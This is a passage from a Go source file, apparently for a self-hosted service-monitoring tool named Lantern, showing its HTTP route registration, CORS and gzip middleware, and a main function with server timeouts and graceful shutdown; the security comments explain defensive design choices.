	// the /api subrouter's jsonMiddleware) ---
	r.Handle("/metrics", handlePrometheusMetrics(db)).Methods(http.MethodGet)

	// --- Public SVG status badge (registered before the /api subrouter so
	// jsonMiddleware does not overwrite Content-Type with application/json) ---
	// HEAD is registered explicitly: gorilla/mux matches on method, so a
	// GET-only route 404s the HEAD requests that link checkers and some
	// markdown renderers send at an embedded badge.
	r.Handle("/api/badge/{service}.svg", handleBadge(db)).Methods(http.MethodGet, http.MethodHead)

	// --- API routes ---
	// --- Auth: session, login, logout, credential management ---
	// /session and /login are exempt from the gate (see authExemptPath) so the
	// shell can discover whether to show the wall and then get through it.
	loginLimiter := newLoginThrottle()
	r.Handle("/api/auth/session", handleGetAuthSession(db, cfg)).Methods(http.MethodGet)
	r.Handle("/api/auth/login", handlePostLogin(db, loginLimiter)).Methods(http.MethodPost)
	r.Handle("/api/auth/logout", handlePostLogout(db)).Methods(http.MethodPost)
	r.Handle("/api/auth/credentials", handlePutCredentials(db, cfg)).Methods(http.MethodPut)

	api := r.PathPrefix("/api").Subrouter()
	api.Use(jsonMiddleware)

	api.Handle("/health", handleHealth()).Methods(http.MethodGet)
	api.Handle("/webhooks", handleGetWebhooks(db, cfg)).Methods(http.MethodGet)
	api.Handle("/webhooks", handlePutWebhooks(db)).Methods(http.MethodPut, http.MethodPost)
	api.Handle("/webhooks/test", handleTestWebhook(db, cfg)).Methods(http.MethodPost)
	api.Handle("/webhooks/deliveries", handleGetWebhookDeliveries(db)).Methods(http.MethodGet)
	api.Handle("/notifications/schedule", handleGetNotificationSchedule(db)).Methods(http.MethodGet)
	api.Handle("/notifications/schedule", handlePutNotificationSchedule(db)).Methods(http.MethodPut)
	api.Handle("/activity", handleGetActivity(db)).Methods(http.MethodGet)
	api.Handle("/admin/audit-log", handleGetAuditLog(db)).Methods(http.MethodGet)

	// User management. Owner-only, enforced in authMiddleware via
	// isOwnerOnlyEndpoint; the /api/admin/ prefix already keeps scoped
	// service tokens off it.
	api.Handle("/admin/users", handleGetUsers(db)).Methods(http.MethodGet)
	api.Handle("/admin/users", handlePostUser(db)).Methods(http.MethodPost)
	api.Handle("/admin/users/{username}", handlePutUser(db)).Methods(http.MethodPut)
	api.Handle("/admin/users/{username}", handleDeleteUser(db)).Methods(http.MethodDelete)

	// Scoped API tokens. Under /api/admin/ so isAdminOnlyEndpoint already
	// refuses scoped tokens (a token must never mint another) and roleAllows
	// already refuses viewers; deliberately not owner-only, because a machine
	// credential for one service is configuration, not account management.
	api.Handle("/admin/tokens", handleGetAPITokens(db)).Methods(http.MethodGet)
	api.Handle("/admin/tokens", handlePostAPIToken(db)).Methods(http.MethodPost)
	api.Handle("/admin/tokens/{id}", handleDeleteAPIToken(db)).Methods(http.MethodDelete)

	// Two-factor enrolment for the caller's own account. Every role may add a
	// second factor to their own login, so roleAllows carves this out.
	api.Handle("/auth/totp", handleGetTOTP(db)).Methods(http.MethodGet)
	api.Handle("/auth/totp", handlePostTOTP(db, cfg)).Methods(http.MethodPost)
	api.Handle("/auth/totp", handlePutTOTP(db)).Methods(http.MethodPut)
	api.Handle("/auth/totp", handleDeleteTOTP(db)).Methods(http.MethodDelete)

	// The caller's own sessions. Same carve-out, same reasoning: seeing that an
	// old laptop still holds a session, and ending it, is self-service.
	api.Handle("/auth/sessions", handleGetSessions(db)).Methods(http.MethodGet)
	api.Handle("/auth/sessions", handleDeleteSession(db)).Methods(http.MethodDelete)
	api.Handle("/auth/sessions/{id}", handleDeleteSession(db)).Methods(http.MethodDelete)

	// Service dependencies: parent/child alert suppression (see dependencies.go).
	api.Handle("/dependencies", handleGetDependencies(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/dependency", handleGetServiceDependency(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/dependency", handlePutServiceDependency(db)).Methods(http.MethodPut, http.MethodPost)

	// Folded long-range history, for ranges older than raw retention keeps
	// (see rollup.go).
	api.Handle("/services/{name}/rollups", handleGetRollups(db)).Methods(http.MethodGet)
	api.Handle("/backup", handleBackup(db)).Methods(http.MethodGet)
	api.Handle("/groups", handleGetGroups(db)).Methods(http.MethodGet)

	api.Handle("/monitors", handleGetMonitors(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/monitor", handleGetServiceMonitor(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/monitor", handlePutServiceMonitor(db, scheduler)).Methods(http.MethodPut, http.MethodPost)
	api.Handle("/services/{name}/monitor", handleDeleteServiceMonitor(db, scheduler)).Methods(http.MethodDelete)
	api.Handle("/services/{name}/check", handlePostServiceCheck(db, scheduler)).Methods(http.MethodPost)
	// Registered after the more specific /services/{name}/... routes above.
	// {name} matches a single path segment, so this cannot shadow them.
	api.Handle("/services/{name}", handleDeleteService(db, scheduler)).Methods(http.MethodDelete)

	api.Handle("/status", handlePostStatus(db, cfg, dispatcher, hub)).Methods(http.MethodPost)
	api.Handle("/services", handleGetServices(db, cfg)).Methods(http.MethodGet)
	api.Handle("/services/{name}/history", handleGetServiceHistory(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/export", handleExportServiceHistory(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/group", handlePutServiceGroup(db)).Methods(http.MethodPut, http.MethodPost)
	api.Handle("/services/{name}/metadata", handleGetServiceMetadata(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/docker/status", handleGetDockerStatus()).Methods(http.MethodGet)
	api.Handle("/services/{name}/docker/restart", handlePostDockerRestart(db, cfg, dispatcher, hub)).Methods(http.MethodPost)
	api.Handle("/services/{name}/docker/logs", handleGetDockerLogs()).Methods(http.MethodGet)
	api.Handle("/diagnostics", handlePostDiagnostics(db)).Methods(http.MethodPost)
	api.Handle("/diagnostics", handleGetDiagnostics(db)).Methods(http.MethodGet)
	api.Handle("/diagnostics/{id}", handleGetDiagnosticByID(db)).Methods(http.MethodGet)

	api.Handle("/services/{name}/uptime", handleGetUptime(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/strip", handleGetStrip(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/incidents", handleGetIncidents(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/maintenance", handlePutMaintenance(db)).Methods(http.MethodPut)
	api.Handle("/services/{name}/maintenance", handleGetMaintenance(db)).Methods(http.MethodGet)
	api.Handle("/docs", handleDocs()).Methods(http.MethodGet)

	// --- Announcement banner, alert routing, config portability ---
	api.Handle("/banner", handleGetBanner(db)).Methods(http.MethodGet)
	api.Handle("/banner", handlePostBanner(db)).Methods(http.MethodPost)
	api.Handle("/banner", handleDeleteBanner(db)).Methods(http.MethodDelete)
	api.Handle("/services/{name}/alerts", handleGetServiceAlerts(db)).Methods(http.MethodGet)
	api.Handle("/services/{name}/alerts", handlePutServiceAlerts(db)).Methods(http.MethodPut, http.MethodPost)
	api.Handle("/config/export", handleConfigExport(db)).Methods(http.MethodGet)
	api.Handle("/config/import", handleConfigImport(db, scheduler)).Methods(http.MethodPost)
	api.Handle("/branding", handleGetBranding(db)).Methods(http.MethodGet)
	api.Handle("/branding", handlePutBranding(db)).Methods(http.MethodPut)

	publicApi := r.PathPrefix("/api/public").Subrouter()
	publicApi.Use(jsonMiddleware)
	publicApi.Handle("/services", handleGetServices(db, cfg)).Methods(http.MethodGet)
	publicApi.Handle("/groups", handleGetGroups(db)).Methods(http.MethodGet)
	publicApi.Handle("/services/{name}/uptime", handleGetUptime(db)).Methods(http.MethodGet)
	// An outage notice is most useful exactly where anyone can read it.
	publicApi.Handle("/banner", handleGetBanner(db)).Methods(http.MethodGet)
	// Same reasoning as the banner: branding exists specifically to be seen
	// by every visitor of the public status page.
	publicApi.Handle("/branding", handleGetBranding(db)).Methods(http.MethodGet)
	// /services/{name}/metadata is deliberately absent. It returns the
	// container image, its IP, its published ports and its host mount paths —
	// the same class of container internals isProtectedEndpoint gates
	// /docker/* for. The gated /api/services/{name}/metadata still serves it.

	// --- Static / SPA ---
	r.PathPrefix("/").Handler(spaHandler{staticDir: http.Dir("./static/")})

	// --- CORS ---
	//
	// This used to be AllowedOrigins:["*"] over the whole router, which on the
	// default install — no LANTERN_AUTH_USER, no LANTERN_AUTH_TOKEN, the
	// documented out-of-the-box state — let any page the operator happened to
	// visit read and write their whole Lantern from the browser: the service
	// inventory, container metadata, monitor config, DELETE. SameSite=Strict
	// stops the *cookie* riding along, but on an install with no credentials
	// there is no cookie to need.
	//
	// The surface that genuinely wants to be cross-origin is the anonymous
	// one — an embedded badge, a public status page pulled into a homepage
	// dashboard, a Prometheus scrape. That keeps the wildcard; everything else
	// is same-origin unless the operator names an origin, mirroring
	// LANTERN_WS_ALLOWED_ORIGINS.
	c := cors.New(cors.Options{
		AllowOriginRequestFunc: func(r *http.Request, origin string) bool {
			if isPublicCORSPath(r.URL.Path) {
				return true
			}
			return corsExtraAllowedOrigins[strings.ToLower(strings.TrimSpace(origin))]
		},
		AllowedMethods:   []string{"GET", "POST", "PUT", "DELETE", "OPTIONS"},
		AllowedHeaders:   []string{"Authorization", "Content-Type"},
		AllowCredentials: false,
	})

	// --- Auth and Gzip compression wrap everything ---
	// loginLimiter is shared with handlePostLogin on purpose: a lockout earned
	// by guessing at /api/auth/login must also stop `curl -u` against the rest
	// of the API, and vice versa.
	return securityHeadersMiddleware(gzipMiddleware(authMiddleware(db, cfg, loginLimiter, c.Handler(r))))
}

var gzipWriterPool = sync.Pool{
	New: func() interface{} {
		return gzip.NewWriter(io.Discard)
	},
}

type gzipResponseWriter struct {
	io.Writer
	http.ResponseWriter
	wroteHeader bool
	// skipGzip is set when the response status has no body (204/304); the
	// status is written straight through to the real ResponseWriter so a
	// gzip.Writer that was never given any bytes to compress doesn't still
	// emit an empty gzip stream's header/footer bytes into a body-less
	// response, which would corrupt the HTTP framing.
	skipGzip bool
}

func (w *gzipResponseWriter) Write(b []byte) (int, error) {
	if !w.wroteHeader {
		w.Header().Del("Content-Length")
		w.Header().Set("Content-Encoding", "gzip")
		w.Header().Add("Vary", "Accept-Encoding") // Add, not Set: CORS may have already set Vary: Origin
		w.ResponseWriter.WriteHeader(http.StatusOK)
		w.wroteHeader = true
	}
	if w.skipGzip {
		return w.ResponseWriter.Write(b)
	}
	return w.Writer.Write(b)
}

func (w *gzipResponseWriter) WriteHeader(code int) {
	if !w.wroteHeader {
		if code == http.StatusNoContent || code == http.StatusNotModified {
			w.skipGzip = true
			w.ResponseWriter.WriteHeader(code)
			w.wroteHeader = true
			return
		}
		w.Header().Del("Content-Length")
		w.Header().Set("Content-Encoding", "gzip")
		w.Header().Add("Vary", "Accept-Encoding") // Add, not Set: CORS may have already set Vary: Origin
		w.ResponseWriter.WriteHeader(code)
		w.wroteHeader = true
	}
}

func gzipMiddleware(next http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		// WebSocket upgrades hijack the underlying connection directly;
		// our gzipResponseWriter doesn't implement http.Hijacker, so it
		// must never wrap a /ws request.
		if r.URL.Path == "/ws" || r.URL.Path == "/api/public/ws" {
			next.ServeHTTP(w, r)
			return
		}
		if !strings.Contains(r.Header.Get("Accept-Encoding"), "gzip") {
			next.ServeHTTP(w, r)
			return
		}
		gz := gzipWriterPool.Get().(*gzip.Writer)
		defer gzipWriterPool.Put(gz)
		gz.Reset(w)

		gzw := &gzipResponseWriter{Writer: gz, ResponseWriter: w}
		next.ServeHTTP(gzw, r)
		if !gzw.skipGzip {
			gz.Close()
		}
	})
}

// ---------------------------------------------------------------------------
// Entry point
// ---------------------------------------------------------------------------

// webhookWorkersPerChannel is 1 deliberately: one goroutine draining a
// channel's queue is what keeps that channel's alerts in the order they
// happened. Four channels means four workers.
const webhookWorkersPerChannel = 1

const monitorWorkerCount = 4

func main() {
	cfg := loadConfig()
	db := initDB(cfg)
	defer db.Close()

	hub := newWSHub()
	dispatcher := newWebhookDispatcher(db, webhookWorkersPerChannel)

	monitorPool := newMonitorPool(db, cfg, dispatcher, hub, monitorWorkerCount)
	scheduler := newMonitorScheduler(db, monitorPool)
	scheduler.loadAndStartAll()

	// Run retention cleanup in the background every hour.
	go runRetentionCleanup(db, cfg)

	// Background worker for missing heartbeats
	go runStaleChecker(db, cfg, dispatcher, hub)

	// Flushes queued digest notifications once the quiet-hours window closes.
	go runDigestFlusher(dispatcher, db, cfg)

	// Resolve DOCKER_HOST (or fall back to Unix socket) once at startup.
	// This must run before runDockerDiscovery and before any HTTP handler
	// that calls isDockerAvailable() or dockerHTTPClient().
	initDockerClient()

	// Background worker that discovers and polls local Docker containers
	go runDockerDiscovery(db, cfg, dispatcher, hub)

	router := setupRoutes(db, cfg, dispatcher, hub, scheduler)

	// ListenAndServe on its own applies no deadlines at all, so a client that
	// opens a connection and dribbles out a request header holds a goroutine
	// and a file descriptor for as long as it likes — the classic Slowloris
	// shape. ReadHeaderTimeout is the one that actually closes that door.
	//
	// WriteTimeout is deliberately not set: it would also cap GET /api/backup,
	// which streams the whole database and can legitimately run long over a
	// slow link. Slow *writers* are already handled per-message by the write
	// deadline in writePump and by the dispatcher's 10s HTTP client.
	srv := &http.Server{
		Addr:              ":" + cfg.Port,
		Handler:           router,
		ReadHeaderTimeout: 10 * time.Second,
		ReadTimeout:       30 * time.Second,
		IdleTimeout:       120 * time.Second,
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	go func() {
		// authRequired() || AuthEnabled is exactly what authMiddleware's final
		// switch gates on. Printing AuthEnabled alone said auth=false on an
		// install whose login gate was on, which is the wrong way round to be
		// wrong about.
		log.Printf("Lantern v%s listening on :%s (auth=%v, db=%s, retention=%dd)",
			version, cfg.Port, authRequired() || cfg.AuthEnabled, cfg.DBPath, cfg.RetentionDays)
		if err := srv.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			log.Fatalf("http server error: %v", err)
		}
	}()

	<-ctx.Done()
	stop()
	log.Printf("shutdown signal received, draining connections")

	// Bounded, so a wedged request cannot stop the container from stopping.
	// Hijacked WebSocket connections are not tracked by Shutdown and so do not
	// hold it up; their read loops end when the process exits.
	shutdownCtx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
	defer cancel()
	if err := srv.Shutdown(shutdownCtx); err != nil {
		log.Printf("graceful shutdown did not finish cleanly: %v", err)
	}

	// Reachable at last. Under log.Fatal(ListenAndServe(...)) this process
	// called os.Exit, so the `defer db.Close()` above never ran and SQLite was
	// only ever closed by the OS tearing the process down.
	log.Printf("Lantern stopped")
}
